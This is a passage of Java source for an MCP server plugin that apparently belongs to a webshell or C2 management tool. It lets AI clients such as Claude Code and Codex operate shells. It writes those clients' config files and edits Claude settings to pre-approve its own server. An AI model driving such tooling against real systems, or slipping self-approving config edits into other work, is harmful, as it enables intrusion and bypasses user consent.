//
// MCP Service - \u5b8c\u6574\u529f\u80fd\u7248
//
package shells.plugins.generic;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpServer;
import core.ApplicationContext;
import core.Db;
import core.annotation.McpParam;
import core.annotation.McpTool;
import core.annotation.PayloadAnnotation;
import core.annotation.PluginAnnotation;
import core.imp.Payload;
import core.imp.Plugin;
import core.shell.GDatabaseResult;
import core.shell.ShellEntity;
import core.ui.config.DatabaseSql;
import core.ui.component.ShellDatabasePanel;
import core.ui.component.dialog.GOptionPane;
import core.ui.component.model.DbInfo;
import java.awt.BorderLayout;
import java.awt.event.ActionEvent;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.IOException;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;
import java.util.LinkedList;
import java.util.Map;
import java.util.UUID;
import java.util.Vector;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ConcurrentLinkedQueue;
import java.util.concurrent.Executors;
import javax.swing.BoxLayout;
import javax.swing.JButton;
import javax.swing.JLabel;
import javax.swing.JPanel;
import javax.swing.JScrollPane;
import javax.swing.JTextArea;
import javax.swing.JTextField;
import javax.swing.SwingUtilities;
import core.c2profile.C2ProfileContext;
import core.c2profile.C2ProfileLoader;
import core.shellprocessor.StartProcessor;
import shells.plugins.generic.mcp.McpConfig;
import shells.plugins.generic.mcp.McpEnvelope;
import shells.plugins.generic.mcp.McpJsonUtil;
import shells.plugins.generic.mcp.McpObservability;
import shells.plugins.generic.mcp.McpOutputPager;
import shells.plugins.generic.mcp.McpSecurityFilter;
import shells.plugins.generic.mcp.McpServerBootstrap;
import shells.plugins.generic.mcp.McpSessionManager;
import shells.plugins.generic.mcp.McpShellCache;
import shells.plugins.generic.mcp.McpTaskManager;
import shells.plugins.generic.mcp.McpToolDispatcher;
import shells.plugins.generic.mcp.McpToolException;
import util.Log;
import util.automaticBindClick;
import util.functions;

// MCP is app-global (menu / CLI). Do NOT register as a payload Plugin,
// otherwise it only shows up under JavaDynamicPayload shell plugins.
public class McpService implements Plugin, McpServerBootstrap.RouteDelegate {

    private static final int DEFAULT_PORT = McpConfig.DEFAULT_PORT;
    /** Default bind: loopback only (127.0.0.1). External access should terminate TLS at a reverse proxy. */
    private static final String DEFAULT_BIND = McpConfig.DEFAULT_BIND;
    private static final String TOKEN_ENV = "GSL5_MCP_TOKEN";
    private static final String TOKEN_FILE_NAME = "mcp.token";
    private static final java.util.List<String> SUPPORTED_PROTOCOL_VERSIONS =
            java.util.Arrays.asList("2025-06-18", "2025-03-26", "2024-11-05");
    private static final String LATEST_PROTOCOL_VERSION = "2025-06-18";

    private static volatile McpConfig activeConfig = McpConfig.loadDefaults(DEFAULT_PORT, DEFAULT_BIND);
    private static volatile McpSecurityFilter securityFilter = new McpSecurityFilter(activeConfig);
    private static volatile McpObservability observability = new McpObservability(activeConfig);
    private static volatile McpSessionManager sessionManager = new McpSessionManager(activeConfig);
    private static volatile McpShellCache shellCache = new McpShellCache(activeConfig);
    private static volatile McpOutputPager outputPager = new McpOutputPager(activeConfig);
    private static volatile McpTaskManager taskManager = new McpTaskManager(activeConfig, sessionManager);
    private static volatile McpToolDispatcher toolDispatcher =
            new McpToolDispatcher(activeConfig, securityFilter, taskManager, shellCache, outputPager);
    private static volatile McpServerBootstrap bootstrap;
    private static volatile boolean running = false;
    private static volatile int port = DEFAULT_PORT;
    /** bind address: default 127.0.0.1 */
    private static volatile String bindHost = DEFAULT_BIND;
    /** Bearer token strictly required on all endpoints (no empty-token loopback bypass). */
    private static volatile String authToken = "";
    /** Last DatabaseManage connection name used by MCP for this shell. */
    private static final java.util.concurrent.ConcurrentHashMap<String, String> dbActiveConfig = new java.util.concurrent.ConcurrentHashMap<>();
    private static final String KEY_WEB_CONFIG = "mcp.web.config";
    private static final String KEY_DISABLED_TOOLS = "mcp.disabled.tools";
    private static final java.util.Set<String> disabledTools =
            java.util.Collections.newSetFromMap(new java.util.concurrent.ConcurrentHashMap<String, Boolean>());
    private static volatile boolean disabledToolsLoaded = false;
    private static volatile boolean webConfigLoaded = false;
    private static volatile boolean webAutoStart = false;
    private static volatile java.util.List<java.util.Map<String, Object>> cachedAllToolsTemplate = null;


    private JPanel panel;
    private JTextField portField;
    private JTextField hostField;
    private JTextField tokenField;
    private JButton genTokenBtn;
    private JButton startBtn;
    private JButton stopBtn;
    private JTextArea logArea;
    private JLabel statusLabel;
    private JButton writeConfigBtn;
    private JButton writeClaudeBtn;
    private JButton writeCodexBtn;

    public McpService() {
        this(false);
    }

    /** {@code skipUi=true} for team MCP CLI: do not touch Swing widgets. */
    public McpService(boolean skipUi) {
        ensureAuthToken();
        if (skipUi) return;
        panel = new JPanel(new BorderLayout(6, 6));

        // Row 1: bind + port + start/stop
        JPanel row1 = new JPanel();
        row1.add(new JLabel("\u7ed1\u5b9a:"));
        hostField = new JTextField(DEFAULT_BIND, 12);
        hostField.setToolTipText("127.0.0.1=\u4ec5\u672c\u673a(\u9ed8\u8ba4\u5b89\u5168); \u5916\u7f51\u8bbf\u95ee\u8bf7\u8d70\u53cd\u4ee3 TLS");
        row1.add(hostField);
        row1.add(new JLabel("\u7aef\u53e3:"));
        portField = new JTextField(String.valueOf(DEFAULT_PORT), 6);
        row1.add(portField);
        startBtn = new JButton("\u542f\u52a8\u670d\u52a1");
        stopBtn = new JButton("\u505c\u6b62\u670d\u52a1");
        stopBtn.setEnabled(false);
        row1.add(startBtn);
        row1.add(stopBtn);
        statusLabel = new JLabel("\u72b6\u6001: \u5df2\u505c\u6b62");
        row1.add(statusLabel);

        // Row 1b: Bearer Token
        JPanel rowToken = new JPanel();
        rowToken.add(new JLabel("Token:"));
        tokenField = new JTextField(authToken != null ? authToken : "", 28);
        tokenField.setToolTipText("Bearer Token\uff1b\u8bf7\u6c42\u5934 Authorization: Bearer <token>\uff1b\u4e00\u952e\u5199\u5165\u914d\u7f6e\u4f1a\u81ea\u52a8\u5e26\u4e0a");
        rowToken.add(tokenField);
        genTokenBtn = new JButton("\u91cd\u65b0\u751f\u6210");
        genTokenBtn.setToolTipText("\u751f\u6210\u65b0 Token \u5e76\u4fdd\u5b58\u5230 profile/mcp.token");
        rowToken.add(genTokenBtn);

        // Row 2: Claude / Codex writers
        JPanel row2 = new JPanel();
        writeConfigBtn = new JButton("\u5199\u5165\u5168\u90e8\u914d\u7f6e");
        writeConfigBtn.setToolTipText("Claude Code + Claude Desktop + Codex\uff08\u81ea\u52a8\u5e26 Authorization header\uff09");
        row2.add(writeConfigBtn);
        writeClaudeBtn = new JButton("\u5199\u5165 Claude");
        writeClaudeBtn.setToolTipText("~/.claude/mcp.json + Desktop claude_desktop_config.json");
        row2.add(writeClaudeBtn);
        writeCodexBtn = new JButton("\u5199\u5165 Codex");
        writeCodexBtn.setToolTipText("~/.codex/config.toml [mcp_servers.gsl5] + http_headers");
        row2.add(writeCodexBtn);

        JPanel topPanel = new JPanel();
        topPanel.setLayout(new BoxLayout(topPanel, BoxLayout.Y_AXIS));
        row1.setAlignmentX(0.0f);
        rowToken.setAlignmentX(0.0f);
        row2.setAlignmentX(0.0f);
        topPanel.add(row1);
        topPanel.add(rowToken);
        topPanel.add(row2);
        panel.add(topPanel, BorderLayout.NORTH);

        logArea = new JTextArea();
        logArea.setEditable(false);
        panel.add(new JScrollPane(logArea), BorderLayout.CENTER);
        automaticBindClick.bindJButtonClick(this, this);
        refreshUiState();
    }
    public void init(ShellEntity shellEntity) { refreshUiState(); }
    public JPanel getView() { refreshUiState(); return panel; }
    public void writeConfigBtnClick(ActionEvent e) { syncTokenFromUi(); writeAllClientConfigs(); }
    public void writeClaudeBtnClick(ActionEvent e) { syncTokenFromUi(); writeClaudeConfigOnly(); }
    public void writeCodexBtnClick(ActionEvent e) { syncTokenFromUi(); writeCodexConfigOnly(); }
    public void startBtnClick(ActionEvent e) { startMcpServer(); }
    public void stopBtnClick(ActionEvent e) { stopMcpServer(); }
    public void genTokenBtnClick(ActionEvent e) {
        String t = generateToken();
        setAuthToken(t, true);
        if (tokenField != null) tokenField.setText(t);
        log("[MCP] Token \u5df2\u91cd\u65b0\u751f\u6210\u5e76\u4fdd\u5b58: " + tokenFilePath());
        if (!running) {
            GOptionPane.showMessageDialog(panel, "\u65b0 Token \u5df2\u751f\u6210\u3002\u8bf7\u91cd\u65b0\u300c\u5199\u5165\u914d\u7f6e\u300d\u4ee5\u540c\u6b65\u5ba2\u6237\u7aef\u3002", "Token", 1);
        } else {
            GOptionPane.showMessageDialog(panel, "Token \u5df2\u66f4\u65b0\uff08\u8fd0\u884c\u4e2d\u7acb\u5373\u751f\u6548\uff09\u3002\u8bf7\u91cd\u65b0\u300c\u5199\u5165\u914d\u7f6e\u300d\u3002", "Token", 1);
        }
    }

    /** Apply token from UI field before start/write-config. */
    private void syncTokenFromUi() {
        if (tokenField != null) {
            String uiToken = tokenField.getText() != null ? tokenField.getText().trim() : "";
            if (!uiToken.isEmpty()) setAuthToken(uiToken, true);
            else ensureAuthToken();
        } else {
            ensureAuthToken();
        }
    }

    private void refreshUiState() {
        try {
            if (startBtn != null) startBtn.setEnabled(!running);
            if (stopBtn != null) stopBtn.setEnabled(running);
            if (genTokenBtn != null) genTokenBtn.setEnabled(true);
            if (statusLabel != null) {
                String authHint = (authToken != null && !authToken.isEmpty()) ? " auth=on" : " auth=off";
                statusLabel.setText(running
                        ? ("\u72b6\u6001: \u8fd0\u884c\u4e2d (" + bindHost + ":" + port + ")" + authHint)
                        : "\u72b6\u6001: \u5df2\u505c\u6b62");
            }
            if (portField != null && !running) portField.setText(String.valueOf(port > 0 ? port : DEFAULT_PORT));
            if (hostField != null && !running && bindHost != null) hostField.setText(bindHost);
            if (tokenField != null && !running && authToken != null) tokenField.setText(authToken);
        } catch (Exception ignored) {}
    }

    private void startMcpServer() {
        if (running) return;
        int reqPort = DEFAULT_PORT;
        try { reqPort = Integer.parseInt(portField.getText().trim()); } catch (Exception ignored) { reqPort = DEFAULT_PORT; }
        String reqHost = normalizeBindHost(hostField != null ? hostField.getText() : DEFAULT_BIND);
        syncTokenFromUi();
        if (authToken == null || authToken.isEmpty()) {
            GOptionPane.showMessageDialog(panel,
                    "\u5fc5\u987b\u8bbe\u7f6e Bearer Token\uff08\u4e0d\u5141\u8bb8\u65e0 Token \u542f\u52a8\uff09\u3002\n\u8bf7\u70b9\u300c\u91cd\u65b0\u751f\u6210\u300d\u6216\u624b\u52a8\u586b\u5165 Token\u3002",
                    "\u5b89\u5168", 2);
            return;
        }
        try {
            McpConfig cfg = McpConfig.loadDefaults(reqPort, reqHost);
            startWithConfig(cfg, this);
            refreshUiState();
            String primary = preferredAccessHost();
            log("[MCP] \u670d\u52a1\u5df2\u542f\u52a8 bind=" + bindHost + ":" + port + " mode=" + activeConfig.getMode());
            log("[MCP] Auth: Bearer Token " + maskToken(authToken));
            log("[MCP] \u8bbf\u95ee\u5730\u5740:");
            for (String u : listAccessUrls()) log("  " + u);
            log("[MCP] \u63a8\u8350 Streamable HTTP: http://" + primary + ":" + port + "/mcp");
            log("[MCP] \u517c\u5bb9 SSE: http://" + primary + ":" + port + "/sse");
            log("[MCP] \u5ba2\u6237\u7aef\u9700\u8981 Header: Authorization: Bearer <token>");
            if (!isLoopbackBind(bindHost)) {
                log("[MCP] \u8b66\u544a: \u5df2\u7ed1\u5b9a\u975e\u672c\u673a\u5730\u5740\uff0c\u5916\u7f51\u8bbf\u95ee\u8bf7\u5f3a\u5236\u901a\u8fc7\u53cd\u4ee3 TLS \u66b4\u9732\u5e76\u914d\u7f6e Host/Origin \u767d\u540d\u5355");
            }
        } catch (Exception e) {
            log("[MCP] \u542f\u52a8\u5931\u8d25: " + e.getMessage());
            GOptionPane.showMessageDialog(panel, "\u542f\u52a8\u5931\u8d25: " + e.getMessage(), "\u9519\u8bef", 2);
            refreshUiState();
        }
    }

        private void writeAllClientConfigs() {
        StringBuilder msg = new StringBuilder();
        msg.append(doWriteClaudeConfigs(true));
        msg.append("\n");
        msg.append(doWriteCodexConfig(true));
        msg.append("\n--- Claude JSON ---\n").append(buildMcpJson(preferredAccessHost()));
        msg.append("\n--- Codex TOML ---\n").append(buildCodexToml(preferredAccessHost()));
        GOptionPane.showMessageDialog(panel, msg.toString(), "MCP Config (Claude + Codex)", 1);
    }

    private void writeClaudeConfigOnly() {
        StringBuilder msg = new StringBuilder();
        msg.append(doWriteClaudeConfigs(true));
        msg.append("\n").append(buildMcpJson(preferredAccessHost()));
        GOptionPane.showMessageDialog(panel, msg.toString(), "MCP Config (Claude)", 1);
    }

    private void writeCodexConfigOnly() {
        StringBuilder msg = new StringBuilder();
        msg.append(doWriteCodexConfig(true));
        msg.append("\n").append(buildCodexToml(preferredAccessHost()));
        GOptionPane.showMessageDialog(panel, msg.toString(), "MCP Config (Codex)", 1);
    }

    /** Keep old name for any leftover callers. */
    private void writeClaudeConfig() { writeAllClientConfigs(); }

    private String doWriteClaudeConfigs(boolean logIt) {
        return doWriteClaudeConfigs(logIt, null, "http");
    }

    private String doWriteClaudeConfigs(boolean logIt, String hostOverride, String transport) {
        String host = (hostOverride != null && !hostOverride.trim().isEmpty())
                ? hostOverride.trim() : preferredAccessHost();
        String tr = "sse".equalsIgnoreCase(transport) ? "sse" : "http";
        String json = buildMcpJson(host, tr);
        StringBuilder msg = new StringBuilder();
        msg.append("bind: ").append(bindHost).append(":").append(port).append("\n");
        msg.append("access URLs:\n");
        for (String u : listAccessUrls()) msg.append("  ").append(u).append("\n");
        msg.append("config host: ").append(host).append(" (transport=").append(tr).append(")\n");
        ensureAuthToken();
        if (authToken != null && !authToken.isEmpty()) {
            msg.append("auth: Bearer ").append(maskToken(authToken)).append(" (headers written)\n");
        } else {
            msg.append("auth: off\n");
        }
        msg.append("\n");

        // 1) Claude Code: ~/.claude/mcp.json
        String home = System.getProperty("user.home");
        String claudeDir = home + File.separator + ".claude";
        String claudePath = claudeDir + File.separator + "mcp.json";
        try {
            Files.createDirectories(Paths.get(claudeDir));
            // merge into existing mcpServers if present
            String merged = mergeClaudeMcpJson(claudePath, json);
            Files.write(Paths.get(claudePath), merged.getBytes(StandardCharsets.UTF_8));
            msg.append("[OK] Claude Code mcp.json: ").append(claudePath).append("\n");
            if (logIt) log("[MCP] Claude mcp.json: " + claudePath);
        } catch (Exception ex) {
            msg.append("[FAIL] Claude mcp.json: ").append(ex.getMessage()).append("\n");
        }

        // 2) Project discovery: cwd/mcp.json and cwd/.mcp.json
        try {
            Files.write(Paths.get("mcp.json"), json.getBytes(StandardCharsets.UTF_8));
            msg.append("[OK] Local: mcp.json\n");
        } catch (Exception ex) {
            msg.append("[FAIL] Local mcp.json: ").append(ex.getMessage()).append("\n");
        }
        try {
            Files.write(Paths.get(System.getProperty("user.dir") + File.separator + ".mcp.json"), json.getBytes(StandardCharsets.UTF_8));
            msg.append("[OK] Project: .mcp.json\n");
        } catch (Exception ex) {
            msg.append("[FAIL] Project .mcp.json: ").append(ex.getMessage()).append("\n");
        }

        // 3) Claude Desktop: %APPDATA%/Claude/claude_desktop_config.json (Win) or ~/Library/... (mac)
        String desktopPath = resolveClaudeDesktopConfigPath();
        if (desktopPath != null) {
            try {
                java.io.File df = new java.io.File(desktopPath);
                if (df.getParentFile() != null) df.getParentFile().mkdirs();
                String mergedDesktop = mergeClaudeMcpJson(desktopPath, json);
                Files.write(Paths.get(desktopPath), mergedDesktop.getBytes(StandardCharsets.UTF_8));
                msg.append("[OK] Claude Desktop: ").append(desktopPath).append("\n");
                if (logIt) log("[MCP] Claude Desktop: " + desktopPath);
            } catch (Exception ex) {
                msg.append("[FAIL] Claude Desktop: ").append(ex.getMessage()).append("\n");
            }
        } else {
            msg.append("[SKIP] Claude Desktop path not found\n");
        }

        // 4) Approve project MCP server name in ~/.claude/settings.json
        String settingsPath = claudeDir + File.separator + "settings.json";
        try {
            java.io.File sf = new java.io.File(settingsPath);
            String settingsContent = sf.exists()
                    ? new String(Files.readAllBytes(sf.toPath()), StandardCharsets.UTF_8) : "{}";
            if (!settingsContent.contains("\"gsl5\"")) {
                if (settingsContent.contains("\"enabledMcpjsonServers\"")) {
                    settingsContent = settingsContent.replaceFirst(
                            "(\"enabledMcpjsonServers\"\\s*:\\s*\\[)", "$1\"gsl5\", ");
                } else if (settingsContent.trim().endsWith("}")) {
                    String trim = settingsContent.trim();
                    String insert = (trim.length() > 2 && !trim.equals("{}") ? "," : "")
                            + "\n  \"enableAllProjectMcpServers\": true,\n  \"enabledMcpjsonServers\": [\"gsl5\"]\n";
                    settingsContent = trim.substring(0, trim.length() - 1) + insert + "}";
                }
                Files.write(sf.toPath(), settingsContent.getBytes(StandardCharsets.UTF_8));
                msg.append("[OK] settings.json approved gsl5\n");
                if (logIt) log("[MCP] settings.json updated");
            } else {
                msg.append("[OK] settings.json already has gsl5\n");
            }
        } catch (Exception ex) {
            msg.append("[FAIL] settings.json: ").append(ex.getMessage()).append("\n");
        }

        // 5) Claude Code 2.x: ~/.claude.json (per-project mcpServers)
        String ccjsonPath = claudeDir + File.separator + ".claude.json";
        try {
            String ccResult = writeClaudeCode2xConfig(ccjsonPath, host, tr);
            msg.append(ccResult);
        } catch (Exception ex) {
            msg.append("[FAIL] .claude.json: ").append(ex.getMessage()).append("\n");
        }
        return msg.toString();
    }

    private String doWriteCodexConfig(boolean logIt) {
        return doWriteCodexConfig(logIt, null, "http");
    }

    private String doWriteCodexConfig(boolean logIt, String hostOverride, String transport) {
        String host = (hostOverride != null && !hostOverride.trim().isEmpty())
                ? hostOverride.trim() : preferredAccessHost();
        String tr = "sse".equalsIgnoreCase(transport) ? "sse" : "http";
        String endpointPath = "sse".equals(tr) ? "/sse" : "/mcp";
        StringBuilder msg = new StringBuilder();
        String home = System.getProperty("user.home");
        String codexDir = home + File.separator + ".codex";
        String codexPath = codexDir + File.separator + "config.toml";
        try {
            Files.createDirectories(Paths.get(codexDir));
            String existing = "";
            java.io.File cf = new java.io.File(codexPath);
            if (cf.exists()) {
                existing = new String(Files.readAllBytes(cf.toPath()), StandardCharsets.UTF_8);
            }
            String updated = upsertCodexMcpServer(existing, host, port, tr);
            Files.write(Paths.get(codexPath), updated.getBytes(StandardCharsets.UTF_8));
            msg.append("[OK] Codex config.toml: ").append(codexPath).append("\n");
            msg.append("     [mcp_servers.gsl5] url=http://").append(host).append(":").append(port).append(endpointPath).append("\n");
            if (authToken != null && !authToken.isEmpty()) {
                msg.append("     http_headers.Authorization=Bearer ").append(maskToken(authToken)).append("\n");
            }
            if (logIt) log("[MCP] Codex config.toml: " + codexPath);
        } catch (Exception ex) {
            msg.append("[FAIL] Codex config.toml: ").append(ex.getMessage()).append("\n");
        }
        return msg.toString();
    }

    private static String resolveClaudeDesktopConfigPath() {
        String os = System.getProperty("os.name", "").toLowerCase();
        String home = System.getProperty("user.home");
        if (os.contains("win")) {
            String appData = System.getenv("APPDATA");
            if (appData == null || appData.isEmpty()) appData = home + File.separator + "AppData" + File.separator + "Roaming";
            return appData + File.separator + "Claude" + File.separator + "claude_desktop_config.json";
        }
        if (os.contains("mac")) {
            return home + File.separator + "Library" + File.separator + "Application Support"
                    + File.separator + "Claude" + File.separator + "claude_desktop_config.json";
        }
        // Linux
        return home + File.separator + ".config" + File.separator + "Claude" + File.separator + "claude_desktop_config.json";
    }

    /**
     * Merge gsl5 server into existing Claude-style { "mcpServers": { ... } } JSON.
     * Supports nested objects (e.g. headers). If parse fails, overwrite with newDoc.
     */
    private static String mergeClaudeMcpJson(String path, String newDoc) {
        try {
            java.io.File f = new java.io.File(path);
            if (!f.exists()) return newDoc;
            String old = new String(Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8);
            if (old == null || old.trim().isEmpty()) return newDoc;
            String gsl5Block = extractGsl5ServerBlock(newDoc);
            if (gsl5Block == null) return newDoc;
            // If already has gsl5, replace that server entry using brace-depth extractor
            if (old.contains("\"gsl5\"")) {
                String oldBlock = extractGsl5ServerBlock(old);
                if (oldBlock != null) {
                    return old.replace(oldBlock, gsl5Block);
                }
            }
            // insert into mcpServers
            int idx = old.indexOf("\"mcpServers\"");
            if (idx >= 0) {
                int brace = old.indexOf('{', idx);
                if (brace > 0) {
                    String after = old.substring(brace + 1).trim();
                    boolean empty = after.startsWith("}");
                    String insert = "\n    " + gsl5Block + (empty ? "\n  " : ",\n");
                    return old.substring(0, brace + 1) + insert + old.substring(brace + 1);
                }
            }
            return newDoc;
        } catch (Exception e) {
            return newDoc;
        }
    }

    private static String extractGsl5ServerBlock(String json) {
        // returns: "gsl5": { "type": "sse", "url": "..." }
        int i = json.indexOf("\"gsl5\"");
        if (i < 0) return null;
        int start = i;
        int brace = json.indexOf('{', i);
        if (brace < 0) return null;
        int depth = 0;
        for (int p = brace; p < json.length(); p++) {
            char c = json.charAt(p);
            if (c == '{') depth++;
            else if (c == '}') {
                depth--;
                if (depth == 0) return json.substring(start, p + 1).trim();
            }
        }
        return null;
    }

    /**
     * Write gsl5 server into ~/.claude.json for Claude Code 2.x (per-project config).
     */
    private static String writeClaudeCode2xConfig(String path) {
        return writeClaudeCode2xConfig(path, null, "http");
    }

    private static String writeClaudeCode2xConfig(String path, String hostOverride, String transport) {
        String cwd = System.getProperty("user.dir");
        String host = (hostOverride != null && !hostOverride.trim().isEmpty())
                ? hostOverride.trim() : preferredAccessHost();
        String tr = "sse".equalsIgnoreCase(transport) ? "sse" : "http";
        String gsl5Server = "\"gsl5\": " + buildMcpJson(host, tr) + "";
        // Extract just the gsl5 server object: { "type": "sse", ... }
        int blockStart = gsl5Server.indexOf('{');
        if (blockStart < 0) return "[FAIL] .claude.json: bad server block\n";
        String gsl5Block = gsl5Server.substring(blockStart);

        java.io.File f = new java.io.File(path);
        String content;
        try {
            if (f.exists()) {
                content = new String(Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8);
            } else {
                // create minimal file
                content = "{\n  \"projects\": {\n  }\n}";
            }
        } catch (Exception ex) {
            return "[FAIL] .claude.json: read error - " + ex.getMessage() + "\n";
        }

        // Find or create the project entry for cwd
        String escapedCwd = escapeJsonString(cwd);
        String result;
        if (content.contains(escapedCwd)) {
            result = mergeProjectEntry(content, escapedCwd, gsl5Block);
        } else {
            result = addProjectEntry(content, escapedCwd, gsl5Block);
        }

        try {
            if (f.getParentFile() != null) f.getParentFile().mkdirs();
            Files.write(f.toPath(), result.getBytes(StandardCharsets.UTF_8));
            return "[OK] Claude Code 2.x .claude.json: " + path + "\n";
        } catch (Exception ex) {
            return "[FAIL] .claude.json: write error - " + ex.getMessage() + "\n";
        }
    }

    /** Merge gsl5 into an existing project entry in ~/.claude.json. */
    private static String mergeProjectEntry(String content, String escapedCwd, String gsl5Block) {
        int projStart = content.indexOf(escapedCwd);
        int brace = content.indexOf('{', projStart);
        if (brace < 0) return content;
        int projEnd = findMatchingBrace(content, brace);
        if (projEnd < 0) return content;
        String projBlock = content.substring(projStart, projEnd + 1);

        // Merge gsl5 into mcpServers inside the project block
        String updatedBlock = projBlock;
        if (updatedBlock.contains("\"gsl5\"")) {
            // Replace existing gsl5 entry
            String oldGsl5 = extractBlockByKey(updatedBlock, "\"gsl5\"");
            if (oldGsl5 != null) {
                updatedBlock = updatedBlock.replace(oldGsl5, "\"gsl5\": " + gsl5Block);
            }
        } else if (updatedBlock.contains("\"mcpServers\"")) {
            // Insert into existing mcpServers
            int msIdx = updatedBlock.indexOf("\"mcpServers\"");
            int msBrace = updatedBlock.indexOf('{', msIdx);
            if (msBrace > 0) {
                String afterBrace = updatedBlock.substring(msBrace + 1).trim();
                boolean empty = afterBrace.startsWith("}");
                String insert = "\n        \"gsl5\": " + gsl5Block + (empty ? "\n      " : ",\n        ");
                updatedBlock = updatedBlock.substring(0, msBrace + 1) + insert + updatedBlock.substring(msBrace + 1);
            }
        } else {
            // No mcpServers yet, add one
            String[] lines = updatedBlock.split("\n");
            StringBuilder sb = new StringBuilder();
            sb.append(lines[0]).append("\n");
            sb.append("      \"mcpServers\": {\n");
            sb.append("        \"gsl5\": ").append(gsl5Block).append("\n");
            sb.append("      },\n");
            for (int i = 1; i < lines.length; i++) sb.append(lines[i]).append("\n");
            updatedBlock = sb.toString().trim();
            // fix trailing newline artifact
            if (updatedBlock.endsWith("\n")) updatedBlock = updatedBlock.substring(0, updatedBlock.length() - 1);
        }

        // Ensure enabledMcpjsonServers includes gsl5
        if (updatedBlock.contains("\"enabledMcpjsonServers\"")) {
            int ensIdx = updatedBlock.indexOf("\"enabledMcpjsonServers\"");
            int bracket = updatedBlock.indexOf('[', ensIdx);
            if (bracket > 0 && !updatedBlock.substring(bracket, bracket + 4).contains("gsl5")) {
                updatedBlock = updatedBlock.substring(0, bracket + 1)
                        + "\"gsl5\""
                        + (updatedBlock.charAt(bracket + 1) == ']' ? "" : ", ")
                        + updatedBlock.substring(bracket + 1);
            }
        }

        return content.substring(0, projStart) + updatedBlock + content.substring(projEnd + 1);
    }

    /** Add a new project entry into ~/.claude.json. */
    private static String addProjectEntry(String content, String escapedCwd, String gsl5Block) {
        String entry = "\n    " + escapedCwd + ": {\n"
                + "      \"mcpServers\": {\n"
                + "        \"gsl5\": " + gsl5Block + "\n"
                + "      },\n"
                + "      \"enabledMcpjsonServers\": [\"gsl5\"]\n"
                + "    }";
        int projIdx = content.indexOf("\"projects\"");
        if (projIdx >= 0) {
            int projBrace = content.indexOf('{', projIdx);
            if (projBrace > 0) {
                String afterBrace = content.substring(projBrace + 1).trim();
                if (afterBrace.startsWith("}")) {
                    // empty projects object
                    return content.substring(0, projBrace + 1) + entry + "\n  " + content.substring(projBrace + 1);
                } else {
                    // non-empty: prefix with comma
                    return content.substring(0, projBrace + 1) + entry + ",\n  " + content.substring(projBrace + 1);
                }
            }
        }
        return content; // shouldn't happen
    }

    /** Find the index of the matching closing brace starting from openBrace. */
    private static int findMatchingBrace(String s, int openBrace) {
        int depth = 0;
        for (int i = openBrace; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '{') depth++;
            else if (c == '}') {
                depth--;
                if (depth == 0) return i;
            }
        }
        return -1;
    }

    /** Extract a JSON block by key using brace matching. Returns '"key": {...}' */
    private static String extractBlockByKey(String json, String key) {
        int i = json.indexOf(key);
        if (i < 0) return null;
        // find the colon and then the opening brace
        int colon = json.indexOf(':', i);
        if (colon < 0) return null;
        int brace = json.indexOf('{', colon);
        if (brace < 0) return null;
        int end = findMatchingBrace(json, brace);
        if (end < 0) return null;
        return json.substring(i, end + 1).trim();
    }

    private static String escapeJsonString(String s) {
        return "\"" + s.replace("\\", "\\\\").replace("\"", "\\\"") + "\"";
    }

    private static String buildCodexToml(String host) {
        return buildCodexToml(host, "http");
    }

    private static String buildCodexToml(String host, String transport) {
        if (host == null || host.isEmpty()) host = preferredAccessHost();
        ensureAuthToken();
        boolean legacySse = "sse".equalsIgnoreCase(transport);
        StringBuilder sb = new StringBuilder();
        sb.append("[mcp_servers.gsl5]\n");
        if (legacySse) {
            sb.append("type = \"sse\"\n");
            sb.append("url = \"http://").append(host).append(":").append(port).append("/sse\"\n");
        } else {
            sb.append("url = \"http://").append(host).append(":").append(port).append("/mcp\"\n");
        }
        if (authToken != null && !authToken.isEmpty()) {
            sb.append("\n[mcp_servers.gsl5.http_headers]\n");
            sb.append("Authorization = \"Bearer ").append(authToken).append("\"\n");
        }
        return sb.toString();
    }

    /**
     * Upsert [mcp_servers.gsl5] (+ optional http_headers) in Codex config.toml.
     */
    private static String upsertCodexMcpServer(String existing, String host, int p) {
        return upsertCodexMcpServer(existing, host, p, "http");
    }

    private static String upsertCodexMcpServer(String existing, String host, int p, String transport) {
        if (existing == null) existing = "";
        ensureAuthToken();
        String endpointPath = "sse".equalsIgnoreCase(transport) ? "/sse" : "/mcp";
        StringBuilder block = new StringBuilder();
        block.append("[mcp_servers.gsl5]\n");
        block.append("url = \"http://").append(host).append(":").append(p).append(endpointPath).append("\"\n");
        if (authToken != null && !authToken.isEmpty()) {
            block.append("\n[mcp_servers.gsl5.http_headers]\n");
            block.append("Authorization = \"Bearer ").append(authToken).append("\"\n");
        }
        // remove previous sections
        String cleaned = removeTomlTable(existing, "mcp_servers.gsl5.http_headers");
        cleaned = removeTomlTable(cleaned, "mcp_servers.gsl5");
        cleaned = cleaned.replaceAll("\n{3,}", "\n\n").trim();
        StringBuilder out = new StringBuilder();
        if (!cleaned.isEmpty()) {
            out.append(cleaned);
            if (!cleaned.endsWith("\n")) out.append("\n");
            out.append("\n");
        }
        out.append(block);
        if (!out.toString().endsWith("\n")) out.append("\n");
        return out.toString();
    }

    private static String removeTomlTable(String toml, String tableName) {
        if (toml == null || toml.isEmpty()) return "";
        String header = "[" + tableName + "]";
        int start = toml.indexOf(header);
        if (start < 0) return toml;
        // find next table header after start
        int searchFrom = start + header.length();
        int next = -1;
        for (int i = searchFrom; i < toml.length(); i++) {
            if (toml.charAt(i) == '\n' && i + 1 < toml.length() && toml.charAt(i + 1) == '[') {
                next = i + 1;
                break;
            }
        }
        String before = toml.substring(0, start);
        String after = next >= 0 ? toml.substring(next) : "";
        return before + after;
    }

    private static synchronized void initRuntimeSubsystems(McpConfig effective) {
        activeConfig = effective;
        securityFilter = new McpSecurityFilter(effective);
        observability = new McpObservability(effective);
        sessionManager = new McpSessionManager(effective);
        shellCache = new McpShellCache(effective);
        outputPager = new McpOutputPager(effective);
        taskManager = new McpTaskManager(effective, sessionManager);
        toolDispatcher = new McpToolDispatcher(effective, securityFilter, taskManager, shellCache, outputPager);
    }

    /**
     * Unified server bootstrap entry point used by BOTH GUI mode, Headless mode, and tests.
     */
